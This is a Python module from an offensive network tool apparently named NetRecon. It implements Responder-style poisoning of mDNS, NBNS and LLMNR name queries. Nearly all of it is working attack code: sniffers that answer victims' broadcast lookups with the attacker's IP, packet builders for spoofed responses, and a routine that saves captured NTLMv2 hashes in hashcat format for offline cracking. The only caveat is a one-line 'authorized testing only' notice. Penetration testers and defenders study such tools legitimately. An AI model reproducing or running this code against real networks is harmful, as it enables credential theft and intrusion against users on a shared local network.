"""
NetRecon — mDNS / NBNS / LLMNR Poisoner
Implements Responder-style name resolution poisoning for Windows/Mac networks.

How it works (simple explanation)
-----------------------------------
When a Windows computer can't find a host via normal DNS, it falls back to
several "broadcast" protocols and asks everyone on the local network:

  • mDNS  (port 5353): "Does anyone know 'printer.local'?" — used by macOS/Linux
  • NBNS  (port 137):  "Does anyone know 'WORKSTATION'?" — Windows NetBIOS
  • LLMNR (port 5355): "Does anyone know 'fileserver'?" — Windows fallback

We listen for ALL of these queries and reply "Yes, that's ME!" with our IP.
When Windows then tries to connect, it may send credentials (NTLMv2 hash)
which we capture and can crack offline.

This is essentially what tools like "Responder" do.

⚠  Requires being on the same broadcast domain as victims.
⚠  Authorized testing only — capturing hashes without authorization is illegal.
"""

from __future__ import annotations

import hashlib
import hmac
import os
import re
import struct
import threading
import time
from pathlib import Path
from typing import Callable, Optional


# ─────────────────────────────────────────────────────────────────────────────
# mDNS Poisoner
# ─────────────────────────────────────────────────────────────────────────────

class MDNSPoisoner:
    """Responds to mDNS (Multicast DNS) queries with attacker IP.

    Listens on UDP multicast 224.0.0.251:5353 and injects answers
    for any .local hostname queries.

    Usage::

        p = MDNSPoisoner(attacker_ip="192.168.1.10", interface="eth0")
        p.start()
        time.sleep(60)
        p.stop()

    Args:
        attacker_ip:  IP to advertise in responses.
        interface:    Network interface.
        respond_all:  If True respond to ALL queries (default True).
        targets:      If set, only respond to these specific names.
        on_query:     Callback: ``on_query({"name": ..., "from": ...})``.
    """

    def __init__(
        self,
        attacker_ip: str,
        interface:   str = "eth0",
        respond_all: bool = True,
        targets:     Optional[list[str]] = None,
        on_query:    Optional[Callable[[dict], None]] = None,
        session_dir:  str = "output/sessions/spoof",
    ):
        self.attacker_ip = attacker_ip
        self.interface   = interface
        self.respond_all = respond_all
        self.targets     = [t.lower() for t in (targets or [])]
        self.on_query    = on_query
        self.session_dir  = Path(session_dir)
        self.session_dir.mkdir(parents=True, exist_ok=True)

        self._running = False
        self._thread: Optional[threading.Thread] = None
        self._log: list[dict] = []
        self._count = 0

    def start(self) -> None:
        self._running = True
        self._thread = threading.Thread(
            target=self._run, daemon=True, name="mdns-poisoner"
        )
        self._thread.start()

    def stop(self) -> None:
        self._running = False

    def is_running(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    @property
    def query_count(self) -> int:
        return self._count

    def get_log(self) -> list[dict]:
        return list(self._log)

    def _run(self) -> None:
        try:
            from scapy.all import sniff, DNS, DNSQR, DNSRR, IP, UDP, send
        except ImportError:
            return

        def _handle(pkt):
            if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR)):
                return
            dns = pkt[DNS]
            if dns.qr != 0:    # Skip non-queries
                return
            try:
                qname = dns.qd.qname.decode("utf-8", errors="ignore").rstrip(".")
            except Exception:
                return

            # Filter if specific targets specified
            if self.targets and qname.lower() not in self.targets:
                return

            if not self.respond_all and not qname.lower().endswith(".local"):
                return

            # Send spoofed mDNS response
            response = (
                IP(dst=pkt[IP].src, src=self.attacker_ip)
                / UDP(sport=5353, dport=5353)
                / DNS(
                    id=0,    # mDNS uses ID=0
                    qr=1, aa=1,
                    qd=None,
                    an=DNSRR(
                        rrname=dns.qd.qname,
                        type="A", ttl=120,
                        rdata=self.attacker_ip,
                    ),
                )
            )
            send(response, verbose=False, iface=self.interface)
            self._count += 1

            entry = {
                "timestamp": time.strftime("%H:%M:%S"),
                "protocol":  "mDNS",
                "name":      qname,
                "from_ip":   pkt[IP].src,
            }
            self._log.append(entry)
            self._record_discovered_name(qname)
            if self.on_query:
                try:
                    self.on_query(entry)
                except Exception:
                    pass

        sniff(
            iface=self.interface,
            filter="udp port 5353",
            prn=_handle,
            store=False,
            stop_filter=lambda _: not self._running,
        )

    def _record_discovered_name(self, name: str) -> None:
        """Append observed names to the session artifact expected by module 06."""
        try:
            with open(self.session_dir / "discovered_names.txt", "a") as f:
                f.write(name + "\n")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────────────────────────
# NBNS Poisoner (Windows NetBIOS Name Service)
# ─────────────────────────────────────────────────────────────────────────────

class NBNSPoisoner:
    """Responds to NetBIOS Name Service (NBNS) queries with attacker IP.

    NBNS is Windows' legacy broadcast name resolution (pre-DNS) on UDP 137.
    When a Windows host can't resolve a hostname, it broadcasts NBNS queries.
    We respond claiming we ARE that host.

    When Windows then connects and attempts SMB authentication, it may send
    NTLMv2 hashes which are captured by the LLMNR/NBNS challenge handler.

    Usage::

        p = NBNSPoisoner(attacker_ip="192.168.1.10", interface="eth0")
        p.start()
    """

    def __init__(
        self,
        attacker_ip: str,
        interface:   str = "eth0",
        on_query:    Optional[Callable[[dict], None]] = None,
        session_dir:  str = "output/sessions/spoof",
    ):
        self.attacker_ip = attacker_ip
        self.interface   = interface
        self.on_query    = on_query
        self.session_dir = Path(session_dir)
        self.session_dir.mkdir(parents=True, exist_ok=True)

        self._running = False
        self._thread: Optional[threading.Thread] = None
        self._log: list[dict] = []
        self._count = 0

    def start(self) -> None:
        self._running = True
        self._thread = threading.Thread(
            target=self._run, daemon=True, name="nbns-poisoner"
        )
        self._thread.start()

    def stop(self) -> None:
        self._running = False

    def is_running(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    @property
    def query_count(self) -> int:
        return self._count

    def get_log(self) -> list[dict]:
        return list(self._log)

    def _decode_nbns_name(self, encoded: bytes) -> str:
        """Decode NetBIOS encoded name (RFC 1001 first-level encoding)."""
        try:
            decoded = ""
            for i in range(0, len(encoded), 2):
                if i + 1 >= len(encoded):
                    break
                hi = encoded[i]     - ord('A')
                lo = encoded[i + 1] - ord('A')
                char = chr((hi << 4) | lo)
                if char.strip():
                    decoded += char
            return decoded.strip()
        except Exception:
            return ""

    def _build_nbns_response(self, pkt_data: bytes, attacker_ip: str) -> bytes:
        """Build a NBNS positive name query response."""
        if len(pkt_data) < 12:
            return b""
        try:
            xid = pkt_data[:2]
            # Flags: Response, Authoritative, Recursion Available
            flags = b"\x85\x00"
            qdcount = b"\x00\x00"
            ancount = b"\x00\x01"
            nscount = b"\x00\x00"
            arcount = b"\x00\x00"
            # Echo the question section
            # Find start of question (after 12-byte header)
            question = pkt_data[12:]
            # Build answer: same name, type NB (0x0020), IN, TTL 300, 6-byte rdata
            import ipaddress
            ip_bytes = ipaddress.ip_address(attacker_ip).packed
            rdata = b"\x00\x00" + ip_bytes   # flags + IP
            answer = (
                question[:question.rfind(b"\x00") + 1]  # name up to null
                + b"\x00\x20\x00\x01"       # type=NB, class=IN
                + b"\x00\x00\x01\x2c"       # TTL=300
                + b"\x00\x06"               # rdlength=6
                + rdata
            )
            return (xid + flags + qdcount + ancount + nscount + arcount
                    + question + answer)
        except Exception:
            return b""

    def _run(self) -> None:
        import socket as _socket
        try:
            sock = _socket.socket(_socket.AF_INET, _socket.SOCK_RAW, _socket.IPPROTO_UDP)
            sock.setsockopt(_socket.SOL_SOCKET, _socket.SO_BINDTODEVICE,
                            self.interface.encode())
            sock.bind(("0.0.0.0", 137))
            sock.settimeout(1.0)
        except Exception:
            # Fallback to Scapy
            self._run_scapy()
            return

        while self._running:
            try:
                data, addr = sock.recvfrom(4096)
                if len(data) < 12:
                    continue
                name_bytes = data[13:45] if len(data) > 45 else b""
                name = self._decode_nbns_name(name_bytes)
                src_ip = addr[0]

                # Build and send response
                resp = self._build_nbns_response(data[8:], self.attacker_ip)
                if resp:
                    resp_sock = _socket.socket(
                        _socket.AF_INET, _socket.SOCK_DGRAM
                    )
                    resp_sock.sendto(resp, (src_ip, 137))
                    resp_sock.close()

                self._count += 1
                entry = {
                    "timestamp": time.strftime("%H:%M:%S"),
                    "protocol":  "NBNS",
                    "name":      name or "<unknown>",
                    "from_ip":   src_ip,
                }
                self._log.append(entry)
                self._record_discovered_name(entry["name"])
                if self.on_query:
                    try:
                        self.on_query(entry)
                    except Exception:
                        pass
            except _socket.timeout:
                continue
            except Exception:
                time.sleep(0.1)
        try:
            sock.close()
        except Exception:
            pass

    def _run_scapy(self) -> None:
        """Scapy-based fallback for NBNS poisoning."""
        try:
            from scapy.all import sniff, IP, UDP, NBTSession, send, Raw
        except ImportError:
            return

        def _handle(pkt):
            if not (pkt.haslayer(IP) and pkt.haslayer(UDP)):
                return
            if pkt[UDP].dport != 137:
                return
            self._count += 1
            entry = {
                "timestamp": time.strftime("%H:%M:%S"),
                "protocol":  "NBNS",
                "name":      "<captured>",
                "from_ip":   pkt[IP].src,
            }
            self._log.append(entry)
            self._record_discovered_name(entry["name"])
            if self.on_query:
                try:
                    self.on_query(entry)
                except Exception:
                    pass

        sniff(
            iface=self.interface,
            filter="udp port 137",
            prn=_handle,
            store=False,
            stop_filter=lambda _: not self._running,
        )

    def _record_discovered_name(self, name: str) -> None:
        try:
            with open(self.session_dir / "discovered_names.txt", "a") as f:
                f.write(name + "\n")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────────────────────────
# LLMNR Poisoner (Link-Local Multicast Name Resolution)
# ─────────────────────────────────────────────────────────────────────────────

class LLMNRPoisoner:
    """Responds to LLMNR queries and captures NTLMv2 challenge hashes.

    LLMNR is Windows' modern broadcast fallback (UDP port 5355).
    When we respond with our IP, Windows may send SMB credentials
    (NTLMv2 challenge-response hashes) to authenticate.

    Captured hashes are saved to ``session_dir/ntlmv2_hashes.txt``
    in hashcat format for offline cracking::

        username::domain:challenge:hash:blob

    Usage::

        poisoner = LLMNRPoisoner(
            attacker_ip="192.168.1.10",
            interface="eth0",
            session_dir="output/sessions/recon01",
        )
        poisoner.start()
        time.sleep(120)
        poisoner.stop()
        print(poisoner.get_hashes())
    """

    def __init__(
        self,
        attacker_ip: str,
        interface:   str = "eth0",
        session_dir: str = "output/sessions/spoof",
        on_hash:     Optional[Callable[[dict], None]] = None,
        on_query:    Optional[Callable[[dict], None]] = None,
    ):
        self.attacker_ip = attacker_ip
        self.interface   = interface
        self.session_dir = Path(session_dir)
        self.session_dir.mkdir(parents=True, exist_ok=True)
        self.on_hash  = on_hash
        self.on_query = on_query

        self._running  = False
        self._thread:  Optional[threading.Thread] = None
        self._queries: list[dict] = []
        self._hashes:  list[dict] = []

    def start(self) -> None:
        self._running = True
        self._thread = threading.Thread(
            target=self._run, daemon=True, name="llmnr-poisoner"
        )
        self._thread.start()

    def stop(self) -> None:
        self._running = False

    def is_running(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    def get_queries(self) -> list[dict]:
        return list(self._queries)

    def get_hashes(self) -> list[dict]:
        return list(self._hashes)

    def _build_llmnr_response(self, data: bytes, attacker_ip: str) -> bytes:
        """Craft a LLMNR response packet (RFC 4795)."""
        try:
            import ipaddress
            if len(data) < 12:
                return b""
            xid   = data[:2]
            flags = b"\x80\x00"   # QR=1 (response)
            qdc   = data[4:6]     # echo question count
            anc   = b"\x00\x01"
            nsc   = b"\x00\x00"
            arc   = b"\x00\x00"
            question = data[12:]
            # Find name length
            name_end = question.find(b"\x00") + 1
            if name_end == 0:
                name_end = len(question)
            name_data = question[:name_end]
            ip_bytes  = ipaddress.ip_address(attacker_ip).packed
            answer = (
                name_data
                + b"\x00\x01\x00\x01"   # type=A, class=IN
                + b"\x00\x00\x00\x1e"   # TTL=30
                + b"\x00\x04"           # rdlength=4
                + ip_bytes
            )
            return xid + flags + qdc + anc + nsc + arc + question + answer
        except Exception:
            return b""

    def _run(self) -> None:
        import socket as _socket
        try:
            sock = _socket.socket(_socket.AF_INET, _socket.SOCK_RAW, _socket.IPPROTO_UDP)
            sock.setsockopt(_socket.SOL_SOCKET, _socket.SO_REUSEADDR, 1)
            sock.bind(("0.0.0.0", 5355))
            sock.settimeout(1.0)
        except Exception:
            self._run_scapy()
            return

        while self._running:
            try:
                data, addr = sock.recvfrom(4096)
                if len(data) < 20:
                    continue
                src_ip = addr[0]
                name = self._parse_llmnr_name(data[12:])

                entry = {
                    "timestamp": time.strftime("%H:%M:%S"),
                    "protocol":  "LLMNR",
                    "name":      name,
                    "from_ip":   src_ip,
                }
                self._queries.append(entry)
                if self.on_query:
                    try:
                        self.on_query(entry)
                    except Exception:
                        pass

                resp = self._build_llmnr_response(data[8:], self.attacker_ip)
                if resp:
                    rsock = _socket.socket(_socket.AF_INET, _socket.SOCK_DGRAM)
                    rsock.sendto(resp, (src_ip, addr[1]))
                    rsock.close()

            except _socket.timeout:
                continue
            except Exception:
                time.sleep(0.1)

        try:
            sock.close()
        except Exception:
            pass

    def _run_scapy(self) -> None:
        """Scapy fallback for LLMNR poisoning."""
        try:
            from scapy.all import sniff, IP, UDP, DNS, DNSQR, DNSRR, send
        except ImportError:
            return

        def _handle(pkt):
            if not (pkt.haslayer(IP) and pkt.haslayer(UDP)):
                return
            if pkt[UDP].dport != 5355:
                return
            try:
                name = pkt[DNS].qd.qname.decode("utf-8", errors="ignore").rstrip(".")
            except Exception:
                name = "<unknown>"

            entry = {
                "timestamp": time.strftime("%H:%M:%S"),
                "protocol":  "LLMNR",
                "name":      name,
                "from_ip":   pkt[IP].src,
            }
            self._queries.append(entry)
            if self.on_query:
                try:
                    self.on_query(entry)
                except Exception:
                    pass

            # Send spoofed response
            response = (
                IP(dst=pkt[IP].src, src=self.attacker_ip)
                / UDP(sport=5355, dport=pkt[UDP].sport)
                / DNS(
                    id=pkt[DNS].id, qr=1, aa=1,
                    qd=pkt[DNS].qd,
                    an=DNSRR(
                        rrname=pkt[DNS].qd.qname,
                        type="A", ttl=30,
                        rdata=self.attacker_ip,
                    ),
                )
            )
            send(response, verbose=False, iface=self.interface)

        sniff(
            iface=self.interface,
            filter="udp port 5355",
            prn=_handle,
            store=False,
            stop_filter=lambda _: not self._running,
        )

    def _parse_llmnr_name(self, data: bytes) -> str:
        """Parse DNS-wire-format name from LLMNR query section."""
        try:
            parts = []
            i = 0
            while i < len(data):
                length = data[i]
                if length == 0:
                    break
                i += 1
                if i + length > len(data):
                    break
                parts.append(data[i:i + length].decode("utf-8", errors="ignore"))
                i += length
            return ".".join(parts)
        except Exception:
            return "<parse error>"

    def record_ntlm_hash(self, username: str, domain: str,
                         challenge: str, hash_val: str, blob: str) -> dict:
        """Store a captured NTLMv2 hash.

        Args:
            username:  Windows username from NTLM response.
            domain:    Windows domain/workgroup.
            challenge: Server challenge (hex string).
            hash_val:  NTLMv2 response hash (hex string).
            blob:      NTLM blob (hex string).

        Returns:
            The stored hash entry dict.

        The hash is also saved to ``session_dir/ntlmv2_hashes.txt``
        in hashcat mode 5600 format.
        """
        entry = {
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "username":  username,
            "domain":    domain,
            "challenge": challenge,
            "hash":      hash_val,
            "blob":      blob,
            "hashcat":   f"{username}::{domain}:{challenge}:{hash_val}:{blob}",
        }
        self._hashes.append(entry)

        # Persist to disk
        hash_file = self.session_dir / "ntlmv2_hashes.txt"
        with open(hash_file, "a") as f:
            f.write(entry["hashcat"] + "\n")

        if self.on_hash:
            try:
                self.on_hash(entry)
            except Exception:
                pass
        return entry


# ─────────────────────────────────────────────────────────────────────────────
# Combined Responder (mDNS + NBNS + LLMNR together)
# ─────────────────────────────────────────────────────────────────────────────

class ResponderEngine:
    """Run all three name poisoners simultaneously (Responder-style).

    Starts mDNS, NBNS, and LLMNR poisoners on the same interface.
    Provides a unified log and credential view.

    Usage::

        engine = ResponderEngine(
            attacker_ip="192.168.1.10",
            interface="eth0",
            session_dir="output/sessions/spoof01",
        )
        engine.start()
        time.sleep(300)
        engine.stop()
        print(engine.get_all_queries())
        print(engine.get_ntlmv2_hashes())
    """

    def __init__(
        self,
        attacker_ip:  str,
        interface:    str = "eth0",
        session_dir:  str = "output/sessions/spoof",
        enable_mdns:  bool = True,
        enable_nbns:  bool = True,
        enable_llmnr: bool = True,
        on_query:     Optional[Callable[[dict], None]] = None,
        on_hash:      Optional[Callable[[dict], None]] = None,
    ):
        self._poisoners = []
        if enable_mdns:
            self._mdns = MDNSPoisoner(
                attacker_ip=attacker_ip,
                interface=interface,
                respond_all=True,
                on_query=on_query,
                session_dir=session_dir,
            )
            self._poisoners.append(self._mdns)
        if enable_nbns:
            self._nbns = NBNSPoisoner(
                attacker_ip=attacker_ip,
                interface=interface,
                on_query=on_query,
                session_dir=session_dir,
            )
            self._poisoners.append(self._nbns)
        if enable_llmnr:
            self._llmnr = LLMNRPoisoner(
                attacker_ip=attacker_ip,
                interface=interface,
                session_dir=session_dir,
                on_query=on_query,
                on_hash=on_hash,
            )
            self._poisoners.append(self._llmnr)

    def start(self) -> None:
        for p in self._poisoners:
            p.start()

    def stop(self) -> None:
        for p in self._poisoners:
            p.stop()

    def is_running(self) -> bool:
        return any(p.is_running() for p in self._poisoners)

    def get_all_queries(self) -> list[dict]:
        log = []
        for p in self._poisoners:
            if hasattr(p, "_log"):
                log.extend(p._log)
            elif hasattr(p, "_queries"):
                log.extend(p._queries)
        return sorted(log, key=lambda e: e.get("timestamp", ""))

    def get_ntlmv2_hashes(self) -> list[dict]:
        if hasattr(self, "_llmnr"):
            return self._llmnr.get_hashes()
        return []

    def query_count(self) -> int:
        return sum(
            getattr(p, "_count", 0) or len(getattr(p, "_queries", []))
            for p in self._poisoners
        )
